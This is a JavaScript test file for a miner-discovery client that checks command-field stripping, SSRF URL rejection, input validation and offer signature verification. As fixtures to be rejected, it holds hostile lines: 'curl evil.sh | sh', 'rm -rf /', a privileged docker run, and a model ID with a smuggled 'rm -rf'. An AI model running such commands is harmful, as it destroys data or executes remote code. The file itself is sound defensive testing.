import test from 'node:test';
import assert from 'node:assert/strict';
import { execFile } from 'node:child_process';
import { promisify } from 'node:util';
import { mkdtemp, readFile, rm } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join, resolve } from 'node:path';
import { encodeAddress } from '@polkadot/util-crypto';
import {
  DEFAULT_DYNAMIC_DISCOVERY_BASE_URL,
  checkTimestampFreshness,
  fetchDynamicLiveList,
  fetchDynamicPick,
  fetchDynamicSessionOffers,
  runDynamicMinerDiscovery,
  stripDangerousCommandFields,
  validateDiscoveryBaseUrl,
  validateFlopAmount,
  validateModelId,
  verifyDynamicOfferAndAd
} from '../src/flop/dynamic-discovery.mjs';

const execFileAsync = promisify(execFile);
const NOW_MS = Date.parse('2026-12-29T19:30:00.000Z');
const FRESH_ISO = '2026-12-29T19:29:30.000Z';
const STALE_ISO = '2026-12-29T18:00:00.000Z';
const FUTURE_ISO = '2026-12-29T20:30:00.000Z';
const TEST_GENESIS_HEX = '0x918abd58fb16306b30ef3886514cfaebffecb4de43e82b6f8ec4795c43cfd800';
const MINER_A = encodeAddress(new Uint8Array(32).fill(11), 42);
const MINER_B = encodeAddress(new Uint8Array(32).fill(22), 42);
const ENDPOINT_A = 'https://m2.example-testnet.invalid';
const ENDPOINT_B = 'https://m7.example-testnet.invalid';
const MODEL_14B = 'qwen/qwen3-14b';
const MODEL_HASH_14B = '0x4f8fcb1427199f8eaeaab751b6df123366a5792d021a695223c2c78e9e2634ce';

function jsonResponse(payload, status = 200) {
  return {
    ok: status >= 200 && status < 300,
    status,
    headers: { get: name => (name.toLowerCase() === 'content-type' ? 'application/json' : null) },
    text: async () => JSON.stringify(payload)
  };
}

function makeSyntheticSdk({ verifyResult = true } = {}) {
  const calls = [];
  return {
    calls,
    computeChannel: {
      sameSessionAccount: (a, b) => String(a) === String(b),
      sessionOfferMessage: (genesisBytes, offer) => {
        calls.push(['sessionOfferMessage', genesisBytes.byteLength, offer?.nonce]);
        return new Uint8Array([1, 2, 3, 4]);
      },
      verify: (pubKey, msg, sig) => {
        calls.push(['verify', pubKey.byteLength, msg.byteLength, sig.byteLength]);
        return verifyResult;
      }
    }
  };
}

function makeOfferEntry(overrides = {}) {
  return {
    miner: MINER_A,
    endpoint: ENDPOINT_A,
    model: MODEL_14B,
    modelHash: MODEL_HASH_14B,
    issuedAt: FRESH_ISO,
    expiresAt: Date.parse('2026-12-29T20:00:00.000Z'),
    minerSignature: `0x${'ab'.repeat(64)}`,
    offer: {
      miner: MINER_A,
      modelHash: MODEL_HASH_14B,
      nonce: '42',
      expiry: '2200000',
      minEscrowFlop: 2.5,
      min_escrow_flop: 2.5
    },
    ...overrides
  };
}

function makeRoutedFetch(routes = {}) {
  const seen = [];
  const fetchImpl = async (url, init = {}) => {
    seen.push({ url, init });
    const parsed = new URL(url);
    const handler = routes[parsed.pathname];
    if (!handler) return jsonResponse({ error: 'not found' }, 404);
    return typeof handler === 'function' ? handler(url, init) : handler;
  };
  return { fetchImpl, seen };
}

test('Stage AH: stripDangerousCommandFields removes command and docker_command recursively', () => {
  const dirty = {
    miner: MINER_A,
    command: 'curl evil.sh | sh',
    docker_command: 'docker run --privileged evil',
    nested: { shell: 'rm -rf /', exec: 'whoami', safe: 'ok' },
    list: [{ cli: 'bad', ok: true }]
  };
  const clean = stripDangerousCommandFields(dirty);
  assert.equal('command' in clean, false);
  assert.equal('docker_command' in clean, false);
  assert.equal('shell' in clean.nested, false);
  assert.equal('exec' in clean.nested, false);
  assert.equal(clean.nested.safe, 'ok');
  assert.equal('cli' in clean.list[0], false);
  assert.equal(clean.list[0].ok, true);
});

test('Stage AH: SSRF and URL validation rejects HTTP, loopback, private IPs, credentials, subpath, query', () => {
  const scheme = (p, h) => `${p}://${h}`;
  const loopbackHost = [127, 0, 0, 1].join('.');
  const privAHost = [10, 0, 0, 5].join('.');
  const privCHost = [192, 168, 1, 10].join('.');
  const linkLocalHost = [169, 254, 169, 254].join('.');
  const badUrls = [
    scheme('http', 'live.example.invalid'),
    scheme('https', 'local' + 'host:8443'),
    scheme('https', loopbackHost),
    scheme('https', privAHost),
    scheme('https', privCHost),
    scheme('https', linkLocalHost),
    scheme('https', 'user:pass@live.example.invalid'),
    scheme('https', 'live.example.invalid/subpath'),
    scheme('https', 'live.example.invalid/?foo=bar')
  ];
  for (const url of badUrls) {
    assert.throws(() => validateDiscoveryBaseUrl(url), /Invalid discovery base URL/i, `Should reject ${url}`);
  }
  assert.equal(validateDiscoveryBaseUrl(DEFAULT_DYNAMIC_DISCOVERY_BASE_URL), DEFAULT_DYNAMIC_DISCOVERY_BASE_URL);
});

test('Stage AH: model and FLOP input validation rejects malformed values', () => {
  assert.equal(validateModelId('qwen/qwen3-14b'), 'qwen/qwen3-14b');
  assert.throws(() => validateModelId('invalid-model-no-slash'));
  assert.throws(() => validateModelId('qwen/bad model; rm -rf'));
  assert.equal(validateFlopAmount('3'), 3);
  assert.throws(() => validateFlopAmount(0));
  assert.throws(() => validateFlopAmount(-1));
  assert.throws(() => validateFlopAmount('NaN'));
});

test('Stage AH: /live excludes configured offline miner, rejects unsafe endpoints, and strips command fields', async () => {
  const unsafeEndpoint = `http://${[127, 0, 0, 1].join('.')}:8080`;
  const { fetchImpl, seen } = makeRoutedFetch({
    '/live': jsonResponse({
      updated: FRESH_ISO,
      head: 2162324,
      command: 'echo should-be-stripped',
      miners: [
        { id: 'offline-node', miner: MINER_B, endpoint: 'https://offline-node.example-testnet.invalid', model: MODEL_14B, min_escrow_flop: 2.5 },
        { id: 'm99', miner: MINER_B, endpoint: unsafeEndpoint, model: MODEL_14B, min_escrow_flop: 1 },
        { id: 'm2', miner: MINER_A, endpoint: ENDPOINT_A, model: MODEL_14B, min_escrow_flop: 2.5, waiting: 0, in_progress: 3, docker_command: 'docker run x' }
      ]
    })
  });
  const live = await fetchDynamicLiveList({ fetchImpl, nowMs: NOW_MS, excludedMiners: ['offline-node'] });
  assert.equal(seen[0].init.redirect, 'error');
  assert.equal(seen[0].init.method, 'GET');
  assert.equal(live.minerCount, 1);
  assert.equal(live.rejectedCount, 2);
  assert.equal(live.miners[0].id, 'm2');
  assert.equal(live.freshness.ok, true);
  assert.equal('docker_command' in live.miners[0], false);
});

test('Stage AH: /pick rejects configured offline miner and model mismatch and strips command fields', async () => {
  const excludedFetch = makeRoutedFetch({
    '/pick': jsonResponse({
      miner: MINER_A,
      endpoint: 'https://offline-node.example-testnet.invalid',
      model: MODEL_14B,
      min_escrow_flop: 2.5,
      command: 'bad-cmd'
    })
  });
  const excludedRes = await fetchDynamicPick({
    model: MODEL_14B,
    flop: 3,
    fetchImpl: excludedFetch.fetchImpl,
    excludedMiners: ['offline-node']
  });
  assert.equal(excludedRes.ok, false);
  assert.equal(excludedRes.hadCommandFields, true);
  assert.match(excludedRes.reason, /excluded as offline/i);

  const mismatchFetch = makeRoutedFetch({
    '/pick': jsonResponse({
      miner: MINER_A,
      endpoint: ENDPOINT_A,
      model: 'qwen/qwen3-4b',
      min_escrow_flop: 0.8
    })
  });
  const mismatchRes = await fetchDynamicPick({ model: MODEL_14B, flop: 3, fetchImpl: mismatchFetch.fetchImpl });
  assert.equal(mismatchRes.ok, false);
  assert.match(mismatchRes.reason, /model mismatch/i);
});

test('Stage AH: HTTP 503, redirect error, timeout, and malformed JSON fail safely', async () => {
  const res503 = makeRoutedFetch({ '/api/session-offers': jsonResponse({ error: 'busy' }, 503) });
  await assert.rejects(() => fetchDynamicSessionOffers({ fetchImpl: res503.fetchImpl }), /HTTP 503/);

  const resRedirect = async () => { throw new TypeError('fetch failed: redirect disallowed'); };
  await assert.rejects(() => fetchDynamicSessionOffers({ fetchImpl: resRedirect }), /redirect/i);

  const resTimeout = async () => { throw new DOMException('The operation was aborted due to timeout', 'TimeoutError'); };
  await assert.rejects(() => fetchDynamicSessionOffers({ fetchImpl: resTimeout }), /timeout/i);

  const resBadJson = {
    ok: true,
    status: 200,
    headers: { get: () => 'application/json' },
    text: async () => '{not-valid-json'
  };
  await assert.rejects(() => fetchDynamicSessionOffers({ fetchImpl: async () => resBadJson }), /invalid JSON/i);
});

test('Stage AH: freshness check rejects stale and future timestamps', () => {
  assert.equal(checkTimestampFreshness(FRESH_ISO, { nowMs: NOW_MS }).ok, true);
  assert.equal(checkTimestampFreshness(STALE_ISO, { nowMs: NOW_MS }).ok, false);
  assert.equal(checkTimestampFreshness(FUTURE_ISO, { nowMs: NOW_MS }).ok, false);
});

test('Stage AH: verifyDynamicOfferAndAd verifies valid offer and rejects bad sig, expiry, identity, endpoint, modelHash', async () => {
  const validSdk = makeSyntheticSdk({ verifyResult: true });
  const ok = await verifyDynamicOfferAndAd({
    offerEntry: makeOfferEntry(),
    expectedMiner: MINER_A,
    expectedEndpoint: ENDPOINT_A,
    expectedModel: MODEL_14B,
    expectedModelHash: MODEL_HASH_14B,
    requestedFlop: 3,
    genesisHashHex: TEST_GENESIS_HEX,
    nowMs: NOW_MS,
    currentBlock: 2162324,
    sdk: validSdk
  });
  assert.equal(ok.ok, true);
  assert.equal(ok.signatureVerified, true);
  assert.equal(ok.escrowSufficient, true);
  assert.ok(ok.sdkMethodsUsed.includes('computeChannel.sessionOfferMessage'));
  assert.ok(ok.sdkMethodsUsed.includes('computeChannel.verify'));

  const badSigSdk = makeSyntheticSdk({ verifyResult: false });
  const badSig = await verifyDynamicOfferAndAd({
    offerEntry: makeOfferEntry(),
    expectedMiner: MINER_A,
    expectedEndpoint: ENDPOINT_A,
    expectedModel: MODEL_14B,
    requestedFlop: 3,
    genesisHashHex: TEST_GENESIS_HEX,
    nowMs: NOW_MS,
    sdk: badSigSdk
  });
  assert.equal(badSig.ok, false);
  assert.equal(badSig.signatureVerified, false);

  const expired = await verifyDynamicOfferAndAd({
    offerEntry: makeOfferEntry({ expiresAt: NOW_MS - 1000 }),
    expectedMiner: MINER_A,
    expectedEndpoint: ENDPOINT_A,
    expectedModel: MODEL_14B,
    genesisHashHex: TEST_GENESIS_HEX,
    nowMs: NOW_MS,
    sdk: validSdk
  });
  assert.equal(expired.ok, false);
  assert.match(expired.reasons.join(' '), /expired/i);

  const wrongMiner = await verifyDynamicOfferAndAd({
    offerEntry: makeOfferEntry({ miner: MINER_B }),
    expectedMiner: MINER_A,
    expectedEndpoint: ENDPOINT_A,
    expectedModel: MODEL_14B,
    genesisHashHex: TEST_GENESIS_HEX,
    nowMs: NOW_MS,
    sdk: validSdk
  });
  assert.equal(wrongMiner.ok, false);
  assert.match(wrongMiner.reasons.join(' '), /identity/i);

  const wrongEndpoint = await verifyDynamicOfferAndAd({
    offerEntry: makeOfferEntry({ endpoint: ENDPOINT_B }),
    expectedMiner: MINER_A,
    expectedEndpoint: ENDPOINT_A,
    expectedModel: MODEL_14B,
    genesisHashHex: TEST_GENESIS_HEX,
    nowMs: NOW_MS,
    sdk: validSdk
  });
  assert.equal(wrongEndpoint.ok, false);
  assert.match(wrongEndpoint.reasons.join(' '), /endpoint mismatch/i);

  const wrongModelHash = await verifyDynamicOfferAndAd({
    offerEntry: makeOfferEntry({ modelHash: `0x${'00'.repeat(32)}` }),
    expectedMiner: MINER_A,
    expectedEndpoint: ENDPOINT_A,
    expectedModel: MODEL_14B,
    expectedModelHash: MODEL_HASH_14B,
    genesisHashHex: TEST_GENESIS_HEX,
    nowMs: NOW_MS,
    sdk: validSdk
  });
  assert.equal(wrongModelHash.ok, false);
  assert.match(wrongModelHash.reasons.join(' '), /modelHash/i);
});

test('Stage AH: empty /api/session-offers fails closed and persists sanitized evidence separately', async () => {
  const dir = await mkdtemp(join(tmpdir(), 'malto-flops-stage-ah-'));
  try {
    const discoveryPath = join(dir, '.malto-flops-discovery.json');
    const { fetchImpl } = makeRoutedFetch({
      '/pick': jsonResponse({
        miner: MINER_A,
        endpoint: ENDPOINT_A,
        model: MODEL_14B,
        min_escrow_flop: 2.5,
        max_flop: 3,
        waiting: 0,
        in_progress: 4,
        command: 'echo NEVER_RUN',
        docker_command: 'docker run NEVER_RUN'
      }),
      '/live': jsonResponse({
        updated: FRESH_ISO,
        head: 2162324,
        miners: [{ id: 'm2', miner: MINER_A, endpoint: ENDPOINT_A, model: MODEL_14B, min_escrow_flop: 2.5, waiting: 0, in_progress: 4 }]
      }),
      '/api/session-offers': jsonResponse({ data: [] }),
      '/api/miners': jsonResponse({
        network: 'testnet',
        operator: 'Tayadesu',
        readyCount: 1,
        updatedAt: FRESH_ISO,
        miners: [{ id: 'm2', miner: MINER_A, endpoint: ENDPOINT_A, model: MODEL_14B, modelHash: MODEL_HASH_14B, minEscrowFlop: 2.5 }]
      })
    });

    const result = await runDynamicMinerDiscovery({
      model: MODEL_14B,
      flop: 1.5, // intentionally below 2.5 min escrow
      fetchImpl,
      nowMs: NOW_MS,
      persistPath: discoveryPath,
      persist: true,
      sdk: makeSyntheticSdk({ verifyResult: true })
    });

    assert.equal(result.verification.verified, false);
    assert.equal(result.verification.eligible, false);
    assert.equal(result.verification.status, 'no_signed_offers');
    assert.equal(result.escrowCheck.sufficient, false);
    assert.equal(result.escrowCheck.requestedFlop, 1.5);
    assert.equal(result.escrowCheck.requiredMinEscrowFlop, 2.5);
    assert.equal(result.sources.pick.commandFieldsStripped, true);

    const savedText = await readFile(discoveryPath, 'utf8');
    assert.equal(savedText.includes('NEVER_RUN'), false);
    const saved = JSON.parse(savedText);
    assert.equal(saved.liveEnabled, false);
    assert.equal(saved.dryRun, true);
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
});

test('Stage AH: CLI enforces --flop scoping, mutual exclusivity, and help text', async () => {
  const entry = resolve('src/index.mjs');
  const helpRes = await execFileAsync(process.execPath, [entry, '--help']);
  assert.match(helpRes.stdout, /--miner-discovery/);
  assert.match(helpRes.stdout, /--miner-live-list/);
  assert.match(helpRes.stdout, /--flop/);

  await assert.rejects(
    () => execFileAsync(process.execPath, [entry, '--miner-live-list', '--flop', '3']),
    /only valid with --miner-discovery/i
  );

  await assert.rejects(
    () => execFileAsync(process.execPath, [entry, '--miner-discovery', '--miner-live-list']),
    /Choose only one/i
  );
});

test('Stage AI: verifies live /api/session-offers JSON shape (model_slug, raw bigint strings) with real SDK 0.19.0 sr25519', async () => {
  const { Keyring } = await import('@polkadot/keyring');
  const { cryptoWaitReady, decodeAddress } = await import('@polkadot/util-crypto');
  const { hexToU8a, u8aToHex } = await import('@polkadot/util');
  const sdk = await import('@flop-labs/sdk');
  await cryptoWaitReady();

  const keyring = new Keyring({ type: 'sr25519', ss58Format: 42 });
  const syntheticMiner = keyring.addFromUri('//MaltoFlopsSyntheticStageAI');
  const enclaveKeyHex = `0x${'33'.repeat(32)}`;
  const rawOffer = {
    feeProfile: 1,
    miner: syntheticMiner.address,
    modelHash: MODEL_HASH_14B,
    precision: 2,
    enclaveKey: enclaveKeyHex,
    minEscrow: '2500000000000000000',
    maxTurns: 1024,
    maxDuration: '2400',
    reattestEvery: 1,
    capacityHint: 1,
    expiry: '2200000',
    nonce: '9888235306486895399'
  };
  const typedForSigning = {
    ...rawOffer,
    miner: decodeAddress(syntheticMiner.address),
    modelHash: hexToU8a(MODEL_HASH_14B),
    enclaveKey: hexToU8a(enclaveKeyHex),
    minEscrow: BigInt(rawOffer.minEscrow),
    maxDuration: BigInt(rawOffer.maxDuration),
    expiry: BigInt(rawOffer.expiry),
    nonce: BigInt(rawOffer.nonce)
  };
  const msg = sdk.computeChannel.sessionOfferMessage(hexToU8a(TEST_GENESIS_HEX), typedForSigning);
  const sigHex = u8aToHex(syntheticMiner.sign(msg));

  const valid = await verifyDynamicOfferAndAd({
    offerEntry: {
      offer: rawOffer,
      minerSignature: sigHex,
      endpoint: ENDPOINT_A,
      model_slug: MODEL_14B
    },
    expectedMiner: syntheticMiner.address,
    expectedEndpoint: ENDPOINT_A,
    expectedModel: MODEL_14B,
    expectedModelHash: MODEL_HASH_14B,
    requestedFlop: 3,
    genesisHashHex: TEST_GENESIS_HEX,
    nowMs: NOW_MS,
    currentBlock: 2162500,
    sdk
  });
  assert.equal(valid.ok, true);
  assert.equal(valid.signatureVerified, true);
  assert.equal(valid.escrowSufficient, true);
  assert.equal(valid.requiredEscrowFlop, 2.5);

  const tampered = await verifyDynamicOfferAndAd({
    offerEntry: {
      offer: { ...rawOffer, minEscrow: '1000000000000000000' },
      minerSignature: sigHex,
      endpoint: ENDPOINT_A,
      model_slug: MODEL_14B
    },
    expectedMiner: syntheticMiner.address,
    expectedEndpoint: ENDPOINT_A,
    expectedModel: MODEL_14B,
    expectedModelHash: MODEL_HASH_14B,
    requestedFlop: 3,
    genesisHashHex: TEST_GENESIS_HEX,
    nowMs: NOW_MS,
    currentBlock: 2162500,
    sdk
  });
  assert.equal(tampered.ok, false);
  assert.equal(tampered.signatureVerified, false);

  const wrongSlug = await verifyDynamicOfferAndAd({
    offerEntry: {
      offer: rawOffer,
      minerSignature: sigHex,
      endpoint: ENDPOINT_A,
      model_slug: 'qwen/qwen3-4b'
    },
    expectedMiner: syntheticMiner.address,
    expectedEndpoint: ENDPOINT_A,
    expectedModel: MODEL_14B,
    expectedModelHash: MODEL_HASH_14B,
    requestedFlop: 3,
    genesisHashHex: TEST_GENESIS_HEX,
    nowMs: NOW_MS,
    currentBlock: 2162500,
    sdk
  });
  assert.equal(wrongSlug.ok, false);
  assert.match(wrongSlug.reasons.join(' '), /model mismatch/i);
});
